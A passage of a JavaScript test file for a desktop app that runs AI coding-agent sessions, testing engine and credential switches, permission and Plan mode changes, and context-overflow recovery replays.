  const other = deviceLinkCreate(r, {}, { retried: { status: 'active', workingDir: '/another/project' } });
  await assert.rejects(createHostRuntimeSession(other.ports, { ...input('prov-a'), id: 'retried' }),
    /\[PRECONDITION_FAILED\] This task id already belongs to a different task/);
  assert.equal(other.rows.length, 0);
  assert.equal(other.started.length, 0);
});

test('Device Link create refuses a supplied or persisted remote Worker before allocation', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const id = 'reserved-remote-worker';
  const dir = buildDialogueWorkspaceDir(id, Date.now());
  const row = { status: 'active', workingDir: dir, agentKind: 'cc', model: 'big', providerId: 'prov-a',
    orcaRemoteLead: '{"leadDeviceId":"lead-device","leadSessionId":"lead-task"}' };
  const { ports, rows, started, input } = deviceLinkCreate(r, {}, { [id]: row });
  for (const marker of [{ orcaRemoteLead: {} }, { vendorOptions: { orcaRemoteWorker: {} } }]) {
    await assert.rejects(createHostRuntimeSession(ports, { ...input('prov-a'), ...marker }),
      { code: 'INVALID_PARAMS' });
  }
  await assert.rejects(createHostRuntimeSession(ports, {
    ...input('prov-a'), id, workingDir: undefined, workspaceKind: 'dialogue',
  }), /This Worker must be opened from its Lead/);
  await assert.rejects(createHostRuntimeSession(ports, {
    ...input('prov-a'), id, workingDir: dir,
  }), /This Worker must be opened from its Lead/);
  assert.deepEqual(rows, []);
  assert.deepEqual(started, []);
  assert.equal(existsSync(dir), false);
});

test('Device Link create: a provider group task is refused with no task row and no runtime', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const { ports, rows, started, input } = deviceLinkCreate(r, { 'group-1': { id: 'group-1' } });
  await assert.rejects(createHostRuntimeSession(ports, input('group-1')),
    { message: '[UNSUPPORTED_CAPABILITY] Host does not yet support provider groups' });
  assert.equal(rows.length, 0, 'no task row');
  assert.equal(started.length, 0, 'no runtime');
});

test('Device Link create refuses an OpenAI account pool and a detached Key history before start', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const key = 'fork-host-fixture-key';
  const group = 'fork-host-fixture-group';
  const { apiKeyMemberForConnection, saveApiKeyPoolMembers, restoreStandaloneApiKeyMember } =
    await import('../../../desktop/src/main/subscription-accounts/apiKeyMembers.ts');
  const { writeAccountBindings } = await import('../../../desktop/src/main/subscription-accounts/store.ts');
  const { ports, rows, started, input } = deviceLinkCreate(r);
  await saveApiKeyPoolMembers(group, [{ connectionId: key }], () => {});
  await assert.rejects(createHostRuntimeSession(ports, input(group)), /UNSUPPORTED_CAPABILITY/);
  const member = apiKeyMemberForConnection(key);
  await restoreStandaloneApiKeyMember(member, () => {});
  await writeAccountBindings(['native:detached-pool-history'], 'openai', member.id, group);
  const detached = deviceLinkCreate(r, {}, { 'detached-old': { status: 'active', workingDir: process.cwd(),
    agentKind: 'cc', model: 'big', providerId: group, sdkSessionId: 'detached-pool-history' } });
  await assert.rejects(createHostRuntimeSession(detached.ports, { ...input('prov-a'), id: 'detached-old' }),
    /UNSUPPORTED_CAPABILITY/);
  assert.deepEqual([rows.length, started.length, detached.rows.length, detached.started.length], [0, 0, 0, 0]);
  assert.doesNotThrow(() => ports.assertProviderExecutionSupported('fresh-direct', key));
});

test('model change at send: switching back to an engine resumes its parked native session', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('park');
  const started = [];
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async opts => { started.push({ agentKind: opts.agentKind, resumeSessionId: opts.resumeSessionId }); return create(opts); };
  const claude = await r.runTurn('park', 'park-1');
  await r.selection.switchAgent({ sessionId: 'park', targetAgentKind: 'codex', model: 'gpt-x', providerId: 'prov-a' });
  await r.h.queue.enqueue('park', { clientId: 'park-2', text: 'on codex' });
  await waitFor(() => { const next = r.h.maker.sessions.get('park'); return next && next !== claude && next.sent.length === 1; });
  const codex = r.h.maker.sessions.get('park');
  r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run('native-codex', 'park');
  codex.emit({ type: 'done', data: {}, sessionTurnGeneration: codex.generation, sessionInstanceId: codex.instanceId });
  await waitFor(() => !r.h.queue.projection('park').active);
  await r.selection.switchAgent({ sessionId: 'park', targetAgentKind: 'claude-code', model: 'big', providerId: 'prov-a' });
  await r.h.queue.enqueue('park', { clientId: 'park-3', text: 'back' });
  await waitFor(() => { const next = r.h.maker.sessions.get('park'); return next && next !== codex && next.sent.length === 1; });
  assert.deepEqual(started, [
    { agentKind: 'claude-code', resumeSessionId: undefined },
    { agentKind: 'codex', resumeSessionId: undefined },
    { agentKind: 'claude-code', resumeSessionId: 'native-park-1' },
  ]);
  const boundaries = r.db.db.prepare("SELECT content FROM messages WHERE session_id = 'park' AND role = 'agent_switch'").all()
    .map(entry => JSON.parse(entry.content));
  assert.deepEqual(boundaries.map(entry => [entry.fromAgentKind, entry.toAgentKind, entry.resumed === true]),
    [['cc', 'codex', false], ['codex', 'cc', true]]);
  const back = r.h.maker.sessions.get('park');
  assert.match(back.sent[0], /switching back to you/, 'the handoff carries only what happened while it was away');
  assert.match(back.sent[0], /back$/, 'followed by the user\'s message');
  assert.equal(r.h.queue.projection('park').error ?? null, null);
});

test('model change at send: an engine switch keeps its thinking choice for the next runtime start', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('think');
  await r.selection.switchAgent({ sessionId: 'think', targetAgentKind: 'codex', model: 'gpt-think', providerId: 'prov-a', thinking: false });
  await r.h.queue.enqueue('think', { clientId: 'think-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('think')?.agentKind === 'codex');
  assert.equal(getThinkingEnabledFromMemory('codex', 'prov-a', 'gpt-think'), false);
  const pushed = r.h.events.filter(event => event.type === 'plugin_push' && event.channel === 'maker:draft-pref:apply');
  assert.deepEqual(pushed.map(event => event.payload),
    [{ agent: 'codex', providerId: 'prov-a', modelId: 'gpt-think', active: false, thinking: false }]);
});

for (const efforts of [['low', 'high'], []]) {
test(`model change at send: a credential switch registered during a turn lands when the turn ends (target effort levels: ${efforts.length ? efforts.join(', ') : 'none'})`, { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  r.h.maker.listActiveSessions = () => [...r.h.maker.sessions.values()];
  const withEfforts = view => ({ ...view, models: { 'claude-code': view.models['claude-code']
    .map(entry => ({ ...entry, efforts, defaultEffort: efforts.at(-1) ?? null })) } });
  r.views.current = [...r.views.current, ...switchViews('claude-code').map(view => ({ ...view, id: 'prov-b' }))]
    .map(withEfforts);
  await r.createTask('settle');
  r.db.db.prepare('UPDATE sessions SET effort = ? WHERE id = ?').run('high', 'settle');
  await r.h.queue.enqueue('settle', { clientId: 'settle-1', text: 'work' });
  await waitFor(() => r.h.maker.sessions.get('settle')?.sent.length === 1);
  const session = r.h.maker.sessions.get('settle');
  await r.selection.registerPendingCredentialSwitch('settle', { model: 'small', providerId: 'prov-b' });
  assert.equal(r.selection.hasPendingCredentialSwitch('settle'), true);
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve));
  assert.equal(r.selection.hasPendingCredentialSwitch('settle'), true, 'the switch waits while the turn runs');
  assert.equal(r.h.maker.sessions.get('settle'), session);
  session.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => !r.selection.hasPendingCredentialSwitch('settle'));
  assert.equal(r.h.maker.sessions.get('settle'), undefined, 'the runtime is closed for the next send');
  assert.equal(getSessionProvider('settle'), 'prov-b');
  const applied = r.h.events.filter(event => event.type === 'plugin_push' && event.channel === 'maker:session-credential-switch-applied');
  assert.deepEqual(applied.map(event => event.payload), [{ sessionId: 'settle', model: 'small', providerId: 'prov-b' }]);
  assert.deepEqual(applied.map(event => event.ownerStamp), [getActiveDataOwnerPushStamp()]);
  assert.deepEqual({ ...r.db.db.prepare('SELECT model, effort, provider_id AS providerId FROM sessions WHERE id = ?').get('settle') },
    { model: 'small', effort: 'high', providerId: 'prov-b' });
});
}

test('model change at send: a window budget rebuild still owed is applied before the message goes out', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  r.h.maker.listActiveSessions = () => [...r.h.maker.sessions.values()];
  t.after(() => { appliedContextWindowBudgets.delete('budget-replay'); pendingSessionContextWindowBudgetReconciles.delete('budget-replay'); });
  await r.createTask('budget-replay');
  await r.h.queue.enqueue('budget-replay', { clientId: 'budget-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('budget-replay')?.sent.length === 1);
  const first = r.h.maker.sessions.get('budget-replay');
  first.emit({ type: 'done', data: {}, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
  await waitFor(() => !r.h.queue.projection('budget-replay').turnInProgress);
  r.budgets.set('budget-replay', 100_000);
  pendingSessionContextWindowBudgetReconciles.add('budget-replay');

  await r.h.queue.enqueue('budget-replay', { clientId: 'budget-2', text: 'second' });
  await waitFor(() => r.h.maker.sessions.get('budget-replay')?.sent.includes('second'));
  assert.notEqual(r.h.maker.sessions.get('budget-replay'), first, 'the message runs on a rebuilt runtime');
  assert.equal(first.sent.includes('second'), false);
  assert.equal(appliedContextWindowBudgets.get('budget-replay'), 100_000);
  assert.equal(pendingSessionContextWindowBudgetReconciles.has('budget-replay'), false);
});

test('model change at send: closing a task\'s runtime clears its window budget bookkeeping', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const listeners = new Set();
  r.h.maker.on = listener => { listeners.add(listener); return () => listeners.delete(listener); };
  const off = r.selection.attachMaker(r.h.maker);
  t.after(() => { off(); appliedContextWindowBudgets.delete('budget-close'); pendingSessionContextWindowBudgetReconciles.delete('budget-close'); });
  await r.createTask('budget-close');
  await r.h.queue.enqueue('budget-close', { clientId: 'close-1', text: 'work' });
  await waitFor(() => r.h.maker.sessions.get('budget-close')?.sent.length === 1);
  const session = r.h.maker.sessions.get('budget-close');
  session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  await waitFor(() => !r.h.queue.projection('budget-close').turnInProgress);
  appliedContextWindowBudgets.set('budget-close', 100_000);
  pendingSessionContextWindowBudgetReconciles.add('budget-close');
  await r.h.maker.closeSession('budget-close');
  for (const listener of listeners) listener({ type: 'session:closed', sessionId: 'budget-close', session: { getUsageSnapshot: () => undefined } });
  assert.equal(appliedContextWindowBudgets.has('budget-close'), false);
  assert.equal(pendingSessionContextWindowBudgetReconciles.has('budget-close'), false);
});

const flushTurns = async () => { for (let i = 0; i < 20; i += 1) await new Promise(resolve => setImmediate(resolve)); };
const sessionPatches = (r, id) => r.h.events.filter(event => event.type === 'session_changed' && event.sessionId === id)
  .map(event => event.patch);
const permissionRow = (r, id) => r.db.db.prepare('SELECT permission_mode AS mode, plan_mode_enabled AS plan FROM sessions WHERE id = ?').get(id);
async function liveTask(r, id) {
  await r.createTask(id);
  return r.runTurn(id, `${id}-1`);
}
function holdPermissionQueue(id) {
  let release;
  let started;
  const ready = new Promise(resolve => { started = resolve; });
  const held = withSessionPermissionChange(id, () => new Promise(resolve => { release = resolve; started(); }));
  return { held, release: async () => { await ready; release(); return held; } };
}

test('permission mode: a change applies to the live runtime, the task row and the clients', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const live = await liveTask(r, 'perm-apply');
  assert.equal(await r.selection.setPermissionMode('perm-apply', 'auto'), true);
  assert.equal(live.options.permissionMode, 'auto');
  assert.equal(permissionRow(r, 'perm-apply').mode, 'auto');
  assert.deepEqual(sessionPatches(r, 'perm-apply').at(-1), { permissionMode: 'auto' });
});

test('permission mode: an invalid mode is refused with INVALID_PARAMS and nothing changes', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const live = await liveTask(r, 'perm-invalid');
  const before = live.options.permissionMode;
  const patchesBefore = sessionPatches(r, 'perm-invalid').length;
  const runtimeSwitches = [];
  const switchRuntime = live.setPermissionMode;
  live.setPermissionMode = async mode => { runtimeSwitches.push(mode); return switchRuntime(mode); };
  await assert.rejects(r.selection.setPermissionMode('perm-invalid', 'everything'), err => err.code === 'INVALID_PARAMS');
  await assert.rejects(r.selection.setPermissionMode(42, 'auto'), err => err.code === 'INVALID_PARAMS');
  assert.deepEqual(runtimeSwitches, [], 'the runtime never switched');
  assert.equal(live.options.permissionMode, before);
  assert.equal(permissionRow(r, 'perm-invalid').mode, 'ask');
  assert.equal(sessionPatches(r, 'perm-invalid').length, patchesBefore, 'no patch reached the clients');
});

test('permission mode: a failed write rolls the runtime back; a missing task is NOT_FOUND; a review task is refused', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const live = await liveTask(r, 'perm-fail');
  r.db.db.exec(`CREATE TRIGGER perm_fail BEFORE UPDATE OF permission_mode ON sessions WHEN NEW.id = 'perm-fail'
    BEGIN SELECT RAISE(ABORT, 'permission write failed'); END;`);
  await assert.rejects(r.selection.setPermissionMode('perm-fail', 'bypassPermissions'), /permission write failed/);
  assert.equal(live.options.permissionMode, 'ask', 'the runtime is back on the stored mode');
  assert.equal(permissionRow(r, 'perm-fail').mode, 'ask');
  await assert.rejects(r.selection.setPermissionMode('perm-missing', 'auto'), err => err.code === 'NOT_FOUND');
  await r.createTask('perm-review');
  r.db.db.prepare("UPDATE sessions SET source = 'review' WHERE id = ?").run('perm-review');
  await assert.rejects(r.selection.setPermissionMode('perm-review', 'auto'), err => err.code === 'UNSUPPORTED_CAPABILITY');
  assert.equal(permissionRow(r, 'perm-review').mode, 'ask');
});

test('permission and Plan mode: a real change revokes the task\'s grant observers; the same value does not', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await liveTask(r, 'perm-grants');
  let revoked = 0;
  const unwatch = watchCredentialGrantRevocation('perm-grants', () => { revoked += 1; });
  t.after(unwatch);
  await r.selection.setPermissionMode('perm-grants', 'ask');
  assert.equal(revoked, 0, 'the same permission mode keeps the grants');
  await r.selection.setPermissionMode('perm-grants', 'auto');
  assert.equal(revoked, 1);
  await r.selection.setPlanMode('perm-grants', false);
  assert.equal(revoked, 1, 'the same Plan mode keeps the grants');
  await r.selection.setPlanMode('perm-grants', true);
  assert.equal(revoked, 2);
});

test('permission mode: two changes of a task run one after the other and the later one stays', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const live = await liveTask(r, 'perm-order');
  const switchRuntime = live.setPermissionMode;
  const calls = [];
  let releaseFirst;
  const firstHeld = new Promise(resolve => { releaseFirst = resolve; });
  live.setPermissionMode = async mode => { calls.push(mode); if (calls.length === 1) await firstHeld; return switchRuntime(mode); };
  const first = r.selection.setPermissionMode('perm-order', 'auto');
  const second = r.selection.setPermissionMode('perm-order', 'bypassPermissions');
  await waitFor(() => calls.length === 1);
  await flushTurns();
  assert.deepEqual(calls, ['auto'], 'the second change waits for the first');
  releaseFirst();
  await Promise.all([first, second]);
  assert.deepEqual(calls, ['auto', 'bypassPermissions']);
  assert.equal(live.options.permissionMode, 'bypassPermissions');
  assert.equal(permissionRow(r, 'perm-order').mode, 'bypassPermissions');
});

test('new input waits for a permission change in flight, and is refused if the account changed', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const enqueue = createUserInputEnqueue({ getOwner: getCurrentDbClientSnapshot, enqueue: (id, input) => r.h.queue.enqueue(id, input) });
  await r.createTask('input-wait');
  const change = holdPermissionQueue('input-wait');
  const entered = enqueue('input-wait', { clientId: 'input-wait-1', text: 'after the change' });
  await flushTurns();
  assert.equal(r.h.maker.sessions.get('input-wait'), undefined, 'nothing started while the change runs');
  await change.release();
  await entered;
  await waitFor(() => r.h.maker.sessions.get('input-wait')?.sent.length === 1);
  await r.createTask('input-owner');
  let owner = getCurrentDbClientSnapshot();
  const ownerEnqueue = createUserInputEnqueue({ getOwner: () => owner, enqueue: (id, input) => r.h.queue.enqueue(id, input) });
  const ownerChange = holdPermissionQueue('input-owner');
  const refused = ownerEnqueue('input-owner', { clientId: 'input-owner-1', text: 'stale' }).then(() => null, err => err);
  await flushTurns();
  owner = { another: 'owner' };
  await ownerChange.release();
  assert.equal((await refused)?.code, 'PRECONDITION_FAILED');
  assert.equal(r.h.maker.sessions.get('input-owner'), undefined);
});

test('the queue\'s next input and a recovery replay do not wait for the permission queue', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('drain');
  await r.h.queue.enqueue('drain', { clientId: 'drain-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('drain')?.sent.length === 1);
  await r.h.queue.enqueue('drain', { clientId: 'drain-2', text: 'second' });
  const session = r.h.maker.sessions.get('drain');
  const change = holdPermissionQueue('drain');
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  session.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => [...r.h.maker.sessions.values()].some(entry => entry.sent.includes('second')));
  await change.release();
});
test('a context recovery replay does not wait for the permission queue', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  const change = holdPermissionQueue('replay-held');
  const first = await r.overflow('replay-held');
  await waitFor(() => { const next = r.h.maker.sessions.get('replay-held'); return next && next !== first && next.sent.length === 1; });
  await change.release();
});

test('Plan mode: a change applies; a runtime\'s own exit is saved, but not for a stale value, a replaced runtime or another account', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const live = await liveTask(r, 'plan');
  live.getPlanMode = () => live.options.planMode ?? false;
  await r.selection.setPlanMode('plan', true);
  assert.equal(live.options.planMode, true);
  assert.equal(permissionRow(r, 'plan').plan, 1);
  assert.deepEqual(sessionPatches(r, 'plan').at(-1), { planModeEnabled: true });
  live.options.planMode = false;
  live.emit({ type: 'plan_mode_changed', data: { enabled: false } });
  await withSessionPermissionChange('plan', async () => {});
  assert.equal(permissionRow(r, 'plan').plan, 0);
  assert.deepEqual(sessionPatches(r, 'plan').at(-1), { planModeEnabled: false });
  assert.equal(r.h.events.some(event => event.event?.type === 'plan_mode_changed' || event.type === 'plan_mode_changed'), false,
    'not delivered as a turn event');
  await r.selection.setPlanMode('plan', true);
  let held = holdPermissionQueue('plan');
  live.options.planMode = false;
  live.emit({ type: 'plan_mode_changed', data: { enabled: false } });
  live.options.planMode = true;
  await held.release();
  await withSessionPermissionChange('plan', async () => {});
  assert.equal(permissionRow(r, 'plan').plan, 1);
  held = holdPermissionQueue('plan');
  live.options.planMode = false;
  live.emit({ type: 'plan_mode_changed', data: { enabled: false } });
  await r.h.maker.closeSession('plan');
  await r.h.queue.enqueue('plan', { clientId: 'plan-2', text: 'next' });
  await waitFor(() => { const next = r.h.maker.sessions.get('plan'); return next && next !== live && next.sent.length === 1; });
  await held.release();
  await withSessionPermissionChange('plan', async () => {});
  assert.equal(permissionRow(r, 'plan').plan, 1);
  const next = r.h.maker.sessions.get('plan');
  next.getPlanMode = () => next.options.planMode ?? false;
  next.options.planMode = false;
  r.selection.persistAgentPlanModeChange({ ownerDb: { client: {}, userId: 'another-owner', clientEpoch: -1 },
    sessionBindings: { getSession: () => next } }, next, { type: 'plan_mode_changed', data: { enabled: false } });
  await withSessionPermissionChange('plan', async () => {});
  assert.equal(permissionRow(r, 'plan').plan, 1);
});

test('Bot: a permission change of a Bot task reaches its other lanes\' rows, grants and clients', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const now = Date.now();
  await r.createTask('bot-main');
  await r.createTask('bot-topic');
  r.db.db.prepare("UPDATE sessions SET source = 'bot' WHERE id IN ('bot-main', 'bot-topic')").run();
  r.db.db.prepare("INSERT INTO bot_profiles (id, display_name, current_version, created_at, updated_at) VALUES ('bot-1', 'Bot', 1, ?, ?)").run(now, now);
  r.db.db.prepare("INSERT INTO bot_profile_versions (id, bot_id, version, capabilities_json, created_at) VALUES ('bot-1-v1', 'bot-1', 1, ?, ?)")
    .run(JSON.stringify({ permissions: 'ask' }), now);
  const link = r.db.db.prepare('INSERT INTO bot_session_links (id, bot_id, session_id, role, created_at) VALUES (?, ?, ?, ?, ?)');
  link.run('link-main', 'bot-1', 'bot-main', 'canonical', now);
  link.run('link-topic', 'bot-1', 'bot-topic', 'channel', now);
  let topicRevoked = 0;
  const unwatch = watchCredentialGrantRevocation('bot-topic', () => { topicRevoked += 1; });
  t.after(unwatch);
  await r.selection.setPermissionMode('bot-main', 'auto');
  assert.equal(permissionRow(r, 'bot-main').mode, 'auto');
  assert.equal(permissionRow(r, 'bot-topic').mode, 'auto');
  assert.deepEqual(sessionPatches(r, 'bot-topic').at(-1), { permissionMode: 'auto' });
  assert.ok(topicRevoked >= 1, 'the other lane\'s grants are dropped');
});

test('the queue api has every member the runtime selection calls', { timeout: 30_000 }, async t => {
  const h = createHarness();
  t.after(() => h.queue.dispose());
  for (const member of HOST_RUNTIME_SELECTION_QUEUE_MEMBERS) assert.equal(typeof h.queue[member], 'function', member);
  const startPorts = h.queue.startPorts();
  for (const port of HOST_RUNTIME_START_PORTS) assert.equal(typeof startPorts[port], 'function', port);
});

test('context recovery assembly: an overflow rebuilds the task and replays the message on a new runtime, with no error left', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  const first = await r.overflow('assembled-ok');
  await waitFor(() => { const next = r.h.maker.sessions.get('assembled-ok'); return next && next !== first && next.sent.length === 1; });
  const replayed = r.h.maker.sessions.get('assembled-ok');
  const { handoff } = r.marker('assembled-ok');
  assert.deepEqual(replayed.sent, [`${handoff}\n\nlong task`], 'the replay sends the user\'s message once, after the summary');
  assert.equal(replayed.options.resumeSessionId, undefined, 'the new runtime does not resume the overflowed context');
  await waitFor(() => !r.h.queue.projection('assembled-ok').error);
  assert.equal(r.rows('assembled-ok', 'context_rebuild').length, 1, 'the rebuild marker is committed');
  const rebuilt = r.h.events.filter(event => event.type === 'session_changed' && event.sessionId === 'assembled-ok'
    && event.patch && 'sdkSessionId' in event.patch);
  assert.equal(rebuilt.length, 1);
  assert.deepEqual(Object.keys(rebuilt[0].patch).sort(), ['contextTokens', 'sdkSessionId', 'updatedAt']);
  assert.equal(rebuilt[0].patch.sdkSessionId, null);
  assert.equal(rebuilt[0].patch.contextTokens, 0);
  assert.ok(Number.isFinite(Date.parse(rebuilt[0].patch.updatedAt)), 'with the commit\'s update time');
  assert.equal(r.rows('assembled-ok', 'user').length, 1, 'the replay writes no second user row');
  assert.equal((await readMessagesList('assembled-ok')).find(row => row.role === 'user')?.agentMeta?.inputNotice, undefined);
  assert.equal(r.rows('assembled-ok', 'error').length, 0, 'a recovered overflow writes no error row');
  assert.equal(r.h.events.filter(event => event.sessionId === 'assembled-ok' && event.type === 'error').length, 0);
  await waitFor(() => r.marker('assembled-ok').consumed === true);
  assert.equal(await r.handoffs.peek('assembled-ok'), null, 'the summary is sent once, and the database knows it');
  const comparable = options => JSON.parse(JSON.stringify(options, (_key, value) => (typeof value === 'function' ? '[function]' : value)));
  const { title, ...replayOptions } = comparable(replayed.options);
  assert.equal(title, 'Recovery fixture');
  assert.deepEqual(replayOptions, comparable(first.options), 'the replay starts its runtime with a normal send\'s options');
  assert.equal(r.h.queue.projection('assembled-ok').queuePaused, false, 'the cleared queue is not left paused');
  replayed.emit({ type: 'done', data: {}, sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId });
  await waitFor(() => !r.h.queue.projection('assembled-ok').running);
});

test('context recovery assembly: one rollover per input runtime, a new one after the runtime is replaced', { timeout: 30_000 }, async t => {
  const r = await assembledRecovery(t);
  assert.equal(r.runtimes.length, 1);
  await r.h.queue.dispose();
  assert.equal(r.runtimes.length, 2, 'a replaced runtime (owner change, shutdown) gets its own rollover');
  assert.notEqual(r.runtimes[0], r.runtimes[1]);
});

test('context recovery assembly: the replay is refused while the task has a live runtime and opens no Git baseline', { timeout: 30_000 }, async t => {
  const git = [];
  const r = await assembledRecovery(t, { getGitSnapshot: () => ({ onTurnStart() { git.push('start'); },
    onTurnAbort() { git.push('abort'); }, onTurnEnd() { git.push('end'); }, onSessionClosed() {} }) });
  await r.db.createTask('assembled-live');
  await r.h.queue.enqueue('assembled-live', { clientId: 'live-input', text: 'hello' });
  const live = await (async () => { await waitFor(() => r.h.maker.sessions.get('assembled-live')?.sent.length === 1); return r.h.maker.sessions.get('assembled-live'); })();
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await waitFor(() => !r.h.queue.projection('assembled-live').running);
  git.length = 0;
  const result = await r.runtimes[0].replay('assembled-live', 'hello', { agentKind: 'claude-code', workingDir: r.db.root });
  assert.deepEqual(result, { accepted: false });
  assert.deepEqual(live.sent, ['hello'], 'nothing reaches the live runtime');
  assert.deepEqual(git, []);
});

test('context recovery assembly: the replay is refused while a turn of the task is still running, even with its runtime gone', { timeout: 30_000 }, async t => {
  const git = [];
  const r = await assembledRecovery(t, { getGitSnapshot: () => ({ onTurnStart() { git.push('start'); },
    onTurnAbort() { git.push('abort'); }, onTurnEnd() { git.push('end'); }, onSessionClosed() {} }) });
  await r.db.createTask('assembled-running');
  await r.h.queue.enqueue('assembled-running', { clientId: 'running-input', text: 'hello' });
  await waitFor(() => r.h.maker.sessions.get('assembled-running')?.sent.length === 1);
  r.h.maker.sessions.delete('assembled-running');
  assert.equal(r.h.queue.projection('assembled-running').turnInProgress, true);
  git.length = 0;
  const result = await r.runtimes[0].replay('assembled-running', 'hello', { agentKind: 'claude-code', workingDir: r.db.root });
  assert.deepEqual(result, { accepted: false });
  assert.equal(r.h.maker.sessions.has('assembled-running'), false, 'no runtime is started');
  assert.deepEqual(git, [], 'no Git baseline');
});

for (const outcome of ['accepted', 'refused', 'throws']) {
  const name = { accepted: 'an accepted replay', refused: 'a refused replay', throws: 'a replay whose send throws' }[outcome];
  test(`context recovery assembly: ${name} leaves no Git baseline record behind`, { timeout: 30_000 }, async t => {
    const coordinator = new GitSnapshotCoordinator({ readAutoSnapshotEnabled: () => false,
      detectRepoRoot: async () => null, getSessionContext: async () => null,
      createShadowSavepoint: async () => { throw new Error('unused'); },
      createShadowMarker: async () => { throw new Error('unused'); },
      logger: { ...quiet, debug() {} } });
    const calls = [];
    const gitSnapshot = {
      onTurnStart: (id, signal) => { calls.push('start'); return coordinator.onTurnStart(id, signal); },
      onTurnAbort: id => { calls.push('abort'); coordinator.onTurnAbort(id); },
      onTurnEnd: id => { calls.push('end'); return coordinator.onTurnEnd(id); },
      onSessionClosed: id => coordinator.onSessionClosed(id),
    };
    const r = await assembledRecovery(t, { getGitSnapshot: () => gitSnapshot });
    const id = `assembled-git-${outcome}`;
    await r.db.createTask(id);
    await r.h.queue.enqueue(id, { clientId: `${id}-input`, text: 'hello' });
    await waitFor(() => r.h.maker.sessions.get(id)?.sent.length === 1);
    const first = r.h.maker.sessions.get(id);
    first.emit({ type: 'done', data: {}, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
    await waitFor(() => !r.h.queue.projection(id).turnInProgress && !coordinator.hasPendingTurnStart(id));
    r.h.maker.sessions.delete(id);
    calls.length = 0;
    if (outcome !== 'accepted') {
      const create = r.h.maker.createSession;
      r.h.maker.createSession = async opts => {
        const session = await create(opts);
        session.send = async (_text, sendOpts = {}) => {
          sendOpts.onTurnReserved?.(++session.generation);
          await sendOpts.onAccepted?.(sendOpts.signal);
          if (outcome === 'throws') throw new Error('vendor failed');
          return { accepted: false };
        };
        return session;
      };
    }
    const replaying = r.runtimes[0].replay(id, 'hello', { agentKind: 'claude-code', workingDir: r.db.root });
    if (outcome === 'throws') await assert.rejects(replaying, /vendor failed/);
    else assert.equal((await replaying).accepted, outcome === 'accepted');
    if (outcome === 'accepted') {
      const replayed = r.h.maker.sessions.get(id);
      replayed.emit({ type: 'done', data: {}, sessionTurnGeneration: replayed.generation, sessionInstanceId: replayed.instanceId });
      await waitFor(() => !r.h.queue.projection(id).turnInProgress);
    }
    await waitFor(() => calls.length >= 2);
    assert.deepEqual(calls, ['start', outcome === 'accepted' ? 'end' : 'abort']);
    assert.equal(coordinator.hasPendingTurnStart(id), false, 'no baseline record is left for the next turn to take');
  });
}

for (const end of ['recovers', 'fails', 'throws', 'rebuilt', 'shutdown']) {
  const label = { recovers: 'recovers', fails: 'fails (a refused replay included)', throws: 'throws', rebuilt: 'is rebuilt', shutdown: 'is drained at shutdown' }[end];
  test(`context recovery: the replay client id is gone once the recovery ${label}`, { timeout: 10_000 }, async t => {
    let release;
    const gate = new Promise(resolve => { release = resolve; });
    let seen;
    let recovery;
    const rollover = {
      claim: () => 'claimed',
      tryRecover: async () => {
        seen = recovery.replayClientId('lifecycle');
        if (end === 'rebuilt') recovery.noteRebuilt('lifecycle');
        await gate;
        if (end === 'throws') throw new Error('recovery failed');
        return end !== 'fails';
      },
    };
    recovery = createHostContextRecovery({ getRollover: () => rollover, publish() {}, log: quiet });
    const history = { reserveTurnErrorPersistId: () => 'row', releaseReservedTurnErrorPersistId() {},
      onTurnErrorEvent() {}, drain: async () => {} };
    const terminal = { session: { id: 'lifecycle', remoteHostId: null }, history,
      event: { type: 'error', data: OVERFLOW }, fields: { inputClientId: 'lifecycle-input' },
      isStopping: false, isGatewayProxyTokenRecovery: false };
    assert.equal(recovery.replayClientId('lifecycle'), undefined, 'no recovery, no client id');
    const claim = recovery.claim(terminal);
    assert.equal(claim, 'claimed');
    recovery.settle(terminal, claim, async () => {});
    await waitFor(() => seen !== undefined);
    assert.equal(seen, 'lifecycle-input', 'the running recovery\'s replay gets the claimed input\'s id');
    if (end === 'shutdown') {
      t.mock.timers.enable({ apis: ['setTimeout'] });
      const draining = recovery.drainForShutdown();
      t.mock.timers.tick(RECOVERY_SHUTDOWN_WAIT_MS);
